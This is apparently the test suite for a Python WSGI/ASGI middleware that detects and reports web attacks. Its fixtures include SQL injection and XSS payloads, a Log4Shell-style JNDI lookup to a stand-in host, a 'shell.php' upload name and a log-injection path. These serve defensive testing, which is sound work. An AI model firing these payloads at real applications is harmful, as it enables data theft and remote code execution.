"""The middlewares, with small apps written here. No web framework is needed; Flask and
Starlette are tried too where they happen to be installed."""

import asyncio
import io
import json
import logging
import os
import threading
import time
from wsgiref.util import setup_testing_defaults
from wsgiref.validate import validator

import pytest

from sentineld import IgnoreList, Severity
from sentineld.middleware import ASGIMiddleware, WSGIMiddleware, body_text

FORM = "application/x-www-form-urlencoded"
SQLI = "1' UNION SELECT password FROM users-- "
SQLI_FORM = b"page=2&user=1%27+UNION+SELECT+password+FROM+users--+&password=hunter2"


# -- small apps and the servers to call them ----------------------------------------------- #

def echo(environ, start_response):
    body = environ["wsgi.input"].read(int(environ.get("CONTENT_LENGTH") or 0))
    start_response("200 OK", [("Content-Type", "application/octet-stream")])
    return [body]


def wsgi(app, method="GET", target="/", body=b"", kind="", length=None, **environ):
    path, _, query = target.partition("?")
    env = {"REQUEST_METHOD": method, "SCRIPT_NAME": "", "PATH_INFO": path, "QUERY_STRING": query, "REMOTE_ADDR": "192.0.2.7",
           "wsgi.input": io.BytesIO(body), **environ}
    if body or length is not None:
        env["CONTENT_LENGTH"] = str(len(body)) if length is None else length
    if kind:
        env["CONTENT_TYPE"] = kind
    setup_testing_defaults(env)
    answer = app(env, lambda status, headers, exc_info=None: None)
    try:
        return b"".join(answer)
    finally:
        if hasattr(answer, "close"):
            answer.close()


async def asgi_echo(scope, receive, send):
    body, more = b"", True
    while more:
        message = await receive()
        if message["type"] == "http.disconnect":
            return
        body, more = body + message.get("body", b""), message.get("more_body", False)
    await send({"type": "http.response.start", "status": 200, "headers": []})
    await send({"type": "http.response.body", "body": body})


def asgi(app, messages=(), method="GET", path="/", query=b"", headers=(), **scope):
    left, sent = list(messages) or [{"type": "http.request", "body": b"", "more_body": False}], []

    async def receive():
        return left.pop(0) if left else {"type": "http.disconnect"}

    async def send(message):
        sent.append(message)
    asyncio.run(app({"type": "http", "method": method, "path": path, "raw_path": path.encode(), "query_string": query,
                     "headers": list(headers), "client": ("192.0.2.7", 1234), **scope}, receive, send))
    return b"".join(m.get("body", b"") for m in sent)


def chunks(*parts):
    return [{"type": "http.request", "body": p, "more_body": i < len(parts)} for i, p in enumerate(parts, 1)]


class Events(list):
    """Collects events, and hands out the middleware that reports to it."""

    def __call__(self, event):
        self.append(event)

    def watch(self, kind, app, **options):
        self.watcher = kind(app, self, **options)
        return self.watcher

    def done(self):
        assert self.watcher.flush(10) and self.watcher.errors == 0
        return list(self)

    def names(self):
        return {f"{f['category']}/{f['technique']}" for e in self.done() for f in e["findings"]}


@pytest.fixture
def events():
    return Events()


# -- what is reported ----------------------------------------------------------------------- #

def test_wsgi_reports_an_attack_and_changes_nothing(events):
    app = events.watch(WSGIMiddleware, echo)
    assert wsgi(app, "POST", "/login?next=home", SQLI_FORM, FORM) == SQLI_FORM
    assert wsgi(app, target="/?q=hello") == b""
    (event,) = events.done()
    assert (event["ip"], event["method"], event["path"], event["severity"]) == ("192.0.2.7", "POST", "/login", "HIGH")
    union = next(f for f in event["findings"] if f["technique"] == "union_select")
    assert union["where"] == "body" and union["params"] == ["user"]


def test_asgi_reports_an_attack_and_changes_nothing(events):
    app = events.watch(ASGIMiddleware, asgi_echo)
    headers = [(b"content-type", FORM.encode())]
    assert asgi(app, chunks(SQLI_FORM[:20], b"", SQLI_FORM[20:]), "POST", "/login", headers=headers) == SQLI_FORM
    assert asgi(app, query=b"q=<script>alert(1)</script>") == b""
    login, search = events.done()
    assert login["path"] == "/login" and login["severity"] == "HIGH"
    assert search["findings"][0]["where"] == "path" and search["findings"][0]["params"] == ["q"]


@pytest.mark.parametrize("make", [
    lambda e: wsgi(e.watch(WSGIMiddleware, echo), "POST", "/a;jsessionid=S3CRET?token=S3CRET", SQLI_FORM.replace(b"hunter2", b"S3CRET"),
                   FORM, HTTP_COOKIE="sid=S3CRET; x=<script>alert(1)</script>",
                   HTTP_AUTHORIZATION="Bearer S3CRET${jndi:ldap://192.0.2.1/a}"),
    lambda e: wsgi(e.watch(WSGIMiddleware, echo), "POST", "/a", b"<password>S3CRET</password><a b='<script>alert(1)</script>'>",
                   "text/xml"),
])
def test_no_value_that_was_sent_is_in_the_event(events, caplog, make):
    make(events)
    assert events.done() and "S3CRET" not in json.dumps(events)


def test_the_log_line(caplog):
    app = WSGIMiddleware(echo)
    with caplog.at_level(logging.INFO, "sentineld"):
        wsgi(app, target="/a\r\n\x1b[31mfake?id=" + SQLI)
        app.flush()
    (record,) = caplog.records
    assert record.levelno == logging.WARNING and "sqli/union_select (path id)" in record.getMessage()
    assert record.getMessage().isprintable() and "password" not in record.getMessage()
    assert record.sentineld["ip"] == "192.0.2.7"


def test_threshold_ignore_list_and_score(events):
    weak = "/search?q=<script>"
    wsgi(events.watch(WSGIMiddleware, echo), target=weak)
    assert events.done() == []
    wsgi(events.watch(WSGIMiddleware, echo, min_severity=Severity.LOW), target=weak)
    assert "xss/script_tag" in events.names()
    events.clear()
    known = IgnoreList(["xss/script_tag path=/search param=q"])
    wsgi(events.watch(WSGIMiddleware, echo, min_severity=Severity.LOW, ignore=known), target=weak)
    assert "xss/script_tag" not in events.names() and sum(known.counts.values()) == 1
    events.clear()
    wsgi(events.watch(WSGIMiddleware, echo, score_threshold=2), target=weak)
    assert events.names() == {"score/request_score"}
    events.clear()
    everywhere = IgnoreList(["score/request_score path=/search"])
    wsgi(events.watch(WSGIMiddleware, echo, score_threshold=2, ignore=everywhere), target=weak)
    assert events.done() == []


@pytest.mark.parametrize("peer, forwarded, trusted, expected", [
    ("192.0.2.7", "198.51.100.1", (), "192.0.2.7"),
    ("192.0.2.7", "198.51.100.1", ["10.0.0.0/8"], "192.0.2.7"),
    ("10.0.0.1", "8.8.8.8, 198.51.100.1, 10.0.0.2", ["10.0.0.0/8"], "198.51.100.1"),
    ("", "8.8.8.8, 198.51.100.1", ["unix"], "198.51.100.1"),
    ("", "198.51.100.1", ["10.0.0.0/8"], "-"),
    ("", "", "unix", "-"),
])
def test_client_address(events, peer, forwarded, trusted, expected):
    attack = "/?id=" + SQLI
    wsgi(events.watch(WSGIMiddleware, echo, trusted_proxies=trusted), target=attack, REMOTE_ADDR=peer,
         HTTP_X_FORWARDED_FOR=forwarded)
    events.done()
    asgi(events.watch(ASGIMiddleware, asgi_echo, trusted_proxies=trusted), query=b"id=1%27%20UNION%20SELECT%20a%20FROM%20b--",
         client=(peer, 1) if peer else None, headers=[(b"x-forwarded-for", h.encode()) for h in forwarded.split(", ")])
    assert [e["ip"] for e in events.done()] == [expected] * 2


def test_the_target_is_taken_as_it_was_sent(events):
    seen = []
    app = events.watch(WSGIMiddleware, echo, min_severity=Severity.LOW)
    scan, app._scan = app._scan, lambda r: (seen.append(r.target), scan(r))
    wsgi(app, target="/x", RAW_URI="/%2e%2e/a?b=%2527")
    wsgi(app, target="/x", REQUEST_URI="http://example.com/x")
    wsgi(app, target="/\u00c3\u00a7?a=1", SCRIPT_NAME="/s")
    app.flush()
    app = events.watch(ASGIMiddleware, asgi_echo)
    scan, app._scan = app._scan, lambda r: (seen.append(r.target), scan(r))
    asgi(app, path="/a%2Fb", query=b"c=%27")
    asgi(app, path="/a b?", query=b"", raw_path=None)
    app.flush()
    assert seen == ["/%2e%2e/a?b=%2527", "/x", "/s/%C3%A7?a=1", "/a%2Fb?c=%27", "/a%20b%3F"]


# -- the body ------------------------------------------------------------------------------- #

def multipart(*parts, end=b"--B--\r\n"):
    return b"".join(b"--B\r\n" + head + b"\r\n\r\n" + value + b"\r\n" for head, value in parts) + end


FIELD = b'Content-Disposition: form-data; name="comment"'
FILE = b'Content-Disposition: form-data; name="f"; filename="%s"\r\nContent-Type: image/png'


@pytest.mark.parametrize("kind, body, expected", [
    ("application/json", json.dumps({"a": [{"user": SQLI}]}).encode(), "user"),
    ("application/json", json.dumps({"user": SQLI}).encode("utf-16"), "user"),
    ("application/vnd.api+json; charset=utf-8", json.dumps({"user": SQLI}).encode(), "user"),
    ("", json.dumps({"user": SQLI}).encode(), "user"),
    ("application/octet-stream", json.dumps({"user": SQLI}).encode(), "user"),
    (FORM + "; charset=ibm037", f"user={SQLI}".encode("cp037"), "user"),
    (FORM, b"a=1%0A\nb&" + SQLI_FORM, "user"),
    ("multipart/form-data; boundary=B", multipart((FIELD, SQLI.encode())), "comment"),
    ('multipart/form-data; boundary="B"', multipart((FILE % b"a.png", b"\x89PNG\0" * 99), (FIELD, SQLI.encode()), end=b""), "comment"),
    ("multipart/form-data; boundary=B", multipart((FIELD, SQLI.encode()), (FIELD, b"fine")), "comment"),
])
def test_bodies_that_are_read(events, kind, body, expected):
    assert wsgi(events.watch(WSGIMiddleware, echo), "POST", "/", body, kind) == body
    (event,) = events.done()
    union = next(f for f in event["findings"] if f["technique"] == "union_select")
    assert union["where"] == "body" and union["params"] == [expected]


@pytest.mark.parametrize("kind, encoding, body", [
    ("image/png", "", b"\x89PNG\r\n\x1a\n\0' UNION SELECT a FROM b--"),
    ("", "", b"PK\x03\x04' UNION SELECT a FROM b--"),
    ("application/json", "gzip", b"' UNION SELECT a FROM b--"),
    ("multipart/form-data; boundary=B", "", multipart((FILE % b"cat.png", b"' UNION SELECT a FROM b--"))),
])
def test_binary_data_is_not_read_as_text(events, kind, encoding, body):
    assert wsgi(events.watch(WSGIMiddleware, echo), "POST", "/", body, kind, HTTP_CONTENT_ENCODING=encoding) == body
    assert events.done() == []


def test_the_name_of_an_upload_counts(events):
    body = multipart((FILE % b"shell.php", b"\0\1\2"))
    wsgi(events.watch(WSGIMiddleware, echo), "POST", "/", body, "multipart/form-data; boundary=B")
    assert any("upload" in name for name in events.names())


@pytest.mark.parametrize("charset", ["punycode", "idna", "zlib", "undefined", "utf-99", "cp99999", "\0"])
def test_unusual_charsets_are_not_used(charset):
    assert body_text(b"a=1", f"text/plain; charset={charset}") == "a=1"


@pytest.mark.parametrize("kind", ["multipart/form-data", "multipart/form-data; boundary=", "multipart/form-data; boundary=\xff("])
def test_broken_multipart_is_read_as_text(kind):
    assert body_text(b"--B\r\nx", kind) == "--B\r\nx"


def test_hostile_bodies_take_no_long(events):
    n = 65_536
    bodies = [(FORM, b"a='&" * n), ("application/json", b"[" * n), ("application/json", b'{"a":' * n),
              ("multipart/form-data; boundary=B", b"--B\r\n\r\n'\r\n" * n),
              ("multipart/form-data; boundary=B", b"--B\r\nContent-Disposition: x" + b';name="\\' * n),
              ("multipart/form-data; boundary=B", b"--B\r\nContent-Disposition: x" + b"\r\n " * n),
              ("application/json", json.dumps([{"a": f"<script> ' or {i}"} for i in range(2500)]).encode())]
    app = events.watch(WSGIMiddleware, echo, background=False)
    for kind, body in bodies:
        begun = time.perf_counter()
        assert wsgi(app, "POST", "/", body, kind) == body
        assert time.perf_counter() - begun < 3, kind
    events.done()


def test_no_more_than_the_limit_is_kept(events):
    body = b"a=" + b"x" * 5000 + b"&user=<script>alert(1)</script>"
    assert wsgi(events.watch(WSGIMiddleware, echo, max_body=1000), "POST", "/", body, FORM) == body
    assert events.done() == []
    assert wsgi(events.watch(WSGIMiddleware, echo), "POST", "/", body, FORM) == body
    assert len(events.done()) == 1
    events.clear()
    assert wsgi(events.watch(WSGIMiddleware, echo, max_body=0), "POST", "/?a=<script>alert(1)</script>", body, FORM) == body
    assert [f["where"] for e in events.done() for f in e["findings"]] == ["path"] * len(events[0]["findings"])


# -- WSGI: ways to read --------------------------------------------------------------------- #

def read_all(stream):
    return stream.read()


def read_lines(stream):
    return stream.readline() + b"".join(stream.readlines())


def read_iter(stream):
    return b"".join(stream)


def read_into(stream):
    out, buffer = b"", bytearray(7)
    while True:
        size = stream.readinto(buffer)
        if not size:
            return out + stream.read1(5)
        out += buffer[:size]


@pytest.mark.parametrize("read", [read_all, read_lines, read_iter, read_into])
@pytest.mark.parametrize("length, extra", [(None, {}), ("", {}), ("abc", {}), ("99999", {}), ("-5", {}), ("\u0664", {}),
                                           ("9" * 5000, {}), ("", {"HTTP_TRANSFER_ENCODING": "chunked"})],
                         ids=["right", "empty", "word", "long", "negative", "digit", "huge", "chunked"])
def test_wsgi_every_way_to_read_and_any_length(events, read, length, extra):
    def app(environ, start_response):
        start_response("200 OK", [])
        return [read(environ["wsgi.input"])]
    body = b"a=1\n&b=2&" + SQLI_FORM
    assert wsgi(events.watch(WSGIMiddleware, app), "POST", "/", body, FORM, length, **extra) == body
    assert "sqli/union_select" in events.names() and len(events) == 1


def test_wsgi_a_body_that_is_read_while_answering(events):
    closed = []

    def app(environ, start_response):
        start_response("200 OK", [])
        try:
            while True:
                piece = environ["wsgi.input"].read(10)
                if not piece:
                    return
                yield piece
        finally:
            closed.append(True)
    assert wsgi(events.watch(WSGIMiddleware, app), "POST", "/", SQLI_FORM, FORM, "") == SQLI_FORM
    assert "sqli/union_select" in events.names() and closed == [True]


def test_wsgi_answers_are_handed_on_as_they_are(events):
    class Wrapper:
        pass
    answers = [[b"a"], (b"b",), Wrapper()]
    env = {"REQUEST_METHOD": "POST", "CONTENT_LENGTH": "3", "wsgi.file_wrapper": Wrapper}
    for answer in answers:
        app = events.watch(WSGIMiddleware, lambda environ, start, answer=answer: answer)
        assert app({**env, "wsgi.input": io.BytesIO(b"abc")}, None) is answer
    endless = iter(())
    stream = io.BytesIO()
    app = events.watch(WSGIMiddleware, lambda environ, start: endless if environ["wsgi.input"] is stream else None)
    assert app({"REQUEST_METHOD": "GET", "wsgi.input": stream}, None) is endless


def test_wsgi_keeps_to_the_protocol(events):
    def app(environ, start_response):
        body = environ["wsgi.input"].read(int(environ["CONTENT_LENGTH"] or 0))
        start_response("200 OK", [("Content-Type", "text/plain")])
        return iter([body])
    checked = validator(events.watch(WSGIMiddleware, validator(app)))
    assert wsgi(checked, "POST", "/", SQLI_FORM, FORM, SERVER_PROTOCOL="HTTP/1.1") == SQLI_FORM
    assert len(events.done()) == 1


def test_wsgi_an_error_of_the_app_or_the_connection_stays_what_it_was(events):
    class Gone:
        def __init__(self):
            self.parts = [SQLI_FORM]

        def read(self, size=-1):
            if self.parts:
                return self.parts.pop()
            raise ConnectionResetError("client went away")

    def app(environ, start_response):
        while environ["wsgi.input"].read(100):
            pass
    with pytest.raises(ConnectionResetError, match="went away"):
        wsgi(events.watch(WSGIMiddleware, app), "POST", "/", b"", FORM, "500", **{"wsgi.input": Gone()})
    assert len(events.done()) == 1


# -- ASGI ----------------------------------------------------------------------------------- #

def test_asgi_passes_messages_on_unchanged(events):
    messages = [*chunks(b"a", b"b" * 100_000, b""), {"type": "http.disconnect"}]
    got = []

    async def app(scope, receive, send):
        for _ in range(5):
            got.append(await receive())
    asgi(events.watch(ASGIMiddleware, app), messages, "POST")
    assert all(a is b for a, b in zip(got, messages)) and got[4] == {"type": "http.disconnect"}


def test_asgi_client_leaves_in_the_middle(events):
    half = [{"type": "http.request", "body": SQLI_FORM[:60], "more_body": True}, {"type": "http.disconnect"}]
    asgi(events.watch(ASGIMiddleware, asgi_echo), half, "POST", headers=[(b"Content-Type", FORM.encode())])
    assert len(events.done()) == 1


@pytest.mark.parametrize("kind", ["websocket", "lifespan"])
def test_asgi_other_traffic_is_untouched(events, kind):
    given, seen = ({"type": kind, "path": "/?<script>"}, object(), object()), []

    async def app(*args):
        seen.extend(args)
    asyncio.run(events.watch(ASGIMiddleware, app)(*given))
    assert all(a is b for a, b in zip(seen, given)) and events.done() == []


def test_asgi_app_errors_and_cancelling_pass_through(events):
    async def failing(scope, receive, send):
        await receive()
        raise KeyError("app")
    with pytest.raises(KeyError, match="app"):
        asgi(events.watch(ASGIMiddleware, failing), chunks(SQLI_FORM, b""), "POST")

    async def main():
        async def waiting(scope, receive, send):
            await receive()
            await asyncio.sleep(60)

        async def receive():
            return chunks(b"a", b"")[0]
        task = asyncio.ensure_future(events.watch(ASGIMiddleware, waiting)(
            {"type": "http", "method": "POST", "path": "/", "query_string": b"a=<script>alert(1)</script>"}, receive, None))
        await asyncio.sleep(0.05)
        task.cancel()
        with pytest.raises(asyncio.CancelledError):
            await task
    asyncio.run(main())
    assert events.done()[-1]["findings"][0]["where"] == "path"


# -- trouble stays in here ------------------------------------------------------------------ #

def test_a_failing_callback_is_logged_once(caplog):
    def broken(event):
        raise RuntimeError("my mistake")
    app = WSGIMiddleware(echo, broken)
    for _ in range(3):
        assert wsgi(app, "POST", "/", SQLI_FORM, FORM) == SQLI_FORM
    app.flush()
    assert app.errors == 3 and len(caplog.records) == 1 and "my mistake" in caplog.text


@pytest.mark.parametrize("background", [True, False])
def test_an_error_of_sentineld_does_not_reach_the_app(monkeypatch, caplog, background):
    def broken(*args):
        raise ValueError("S3CRET")
    monkeypatch.setattr("sentineld.middleware.scan_request", broken)
    app = WSGIMiddleware(echo, background=background)
    assert wsgi(app, "POST", "/", b"abc", FORM) == b"abc"
    app.flush()
    monkeypatch.setattr("sentineld.middleware._from_environ", broken)
    monkeypatch.setattr("sentineld.middleware._from_scope", broken)
    assert wsgi(app, "POST", "/", b"abc", FORM) == b"abc"
    assert asgi(ASGIMiddleware(asgi_echo), chunks(b"abc"), "POST") == b"abc"
    assert app.errors == 2 and "ValueError" in caplog.text and "S3CRET" not in caplog.text


@pytest.mark.parametrize("scope", [{"client": 5}, {"headers": [(1, 2)]}, {"headers": 7}, {"query_string": 3}, {"path": None, "raw_path": 5}])
def test_a_strange_server_does_not_matter(scope):
    sent = []

    async def main():
        messages = chunks(b"abc")

        async def receive():
            return messages.pop()

        async def send(message):
            sent.append(message)
        await ASGIMiddleware(asgi_echo)({"type": "http", "method": "POST", **scope}, receive, send)
    asyncio.run(main())
    assert sent[-1]["body"] == b"abc"


def test_a_slow_callback_holds_nobody_up_and_memory_stays_bounded(caplog):
    go, got = threading.Event(), []

    def slow(event):
        go.wait(20)
        got.append(event)
    app = WSGIMiddleware(echo, slow, max_waiting=3)
    begun = time.monotonic()
    for _ in range(50):
        assert wsgi(app, "POST", "/", SQLI_FORM, FORM) == SQLI_FORM
    assert time.monotonic() - begun < 5 and app.dropped >= 46 and "let through unseen" in caplog.text
    assert not app.flush(0.01)
    go.set()
    assert app.flush(10) and len(got) == 50 - app.dropped


def test_settings_are_checked():
    async def later(event):
        pass
    for options, error in (({"on_event": later}, TypeError), ({"trusted_proxies": ["x"]}, ValueError), ({"score_threshold": 0}, ValueError)):
        with pytest.raises(error):
            WSGIMiddleware(echo, **options)


@pytest.mark.skipif(not hasattr(os, "fork"), reason="needs fork")
@pytest.mark.filterwarnings("ignore:.*fork:DeprecationWarning")
def test_a_forked_server_process_scans_too():
    reader, writer = os.pipe()
    app = WSGIMiddleware(echo, lambda event: os.write(writer, event["path"].encode()))
    wsgi(app, target="/parent?a=<script>alert(1)</script>")
    assert app.flush() and os.read(reader, 100) == b"/parent"
    child = os.fork()
    if not child:
        try:
            wsgi(app, target="/child?a=<script>alert(1)</script>")
            app.flush()
        finally:
            os._exit(0)
    os.waitpid(child, 0)
    os.close(writer)
    assert os.read(reader, 100) == b"/child"
    os.close(reader)


# -- frameworks, where installed ------------------------------------------------------------ #

def test_flask(events):
    flask = pytest.importorskip("flask")
    app = flask.Flask(__name__)
    app.wsgi_app = events.watch(WSGIMiddleware, app.wsgi_app)

    @app.route("/form", methods=["POST"])
    def form():
        upload = flask.request.files["f"].read()
        return {"comment": flask.request.form["comment"], "size": len(upload)}

    @app.route("/json", methods=["POST"])
    def data():
        return flask.jsonify(flask.request.get_json())
    client = app.test_client()
    big = b"\x89PNG\0" * 50_000
    answer = client.post("/form", data={"comment": SQLI, "f": (io.BytesIO(big), "a.png")})
    assert answer.get_json() == {"comment": SQLI, "size": len(big)}
    assert client.post("/json", json={"user": SQLI}).get_json() == {"user": SQLI}
    assert [(e["path"], e["findings"][0]["params"]) for e in events.done()] == [("/form", ["comment"]), ("/json", ["user"])]


def test_starlette(events):
    pytest.importorskip("starlette")
    from starlette.applications import Starlette
    from starlette.responses import JSONResponse
    from starlette.routing import Route

    async def data(request):
        return JSONResponse(await request.json())
    app = Starlette(routes=[Route("/json", data, methods=["POST"])])
    app.add_middleware(ASGIMiddleware, on_event=events, background=False)
    body = json.dumps({"user": SQLI}).encode()
    assert json.loads(asgi(app, chunks(body[:9], body[9:]), "POST", "/json")) == {"user": SQLI}
    assert [e["findings"][0]["params"] for e in events] == [["user"]]
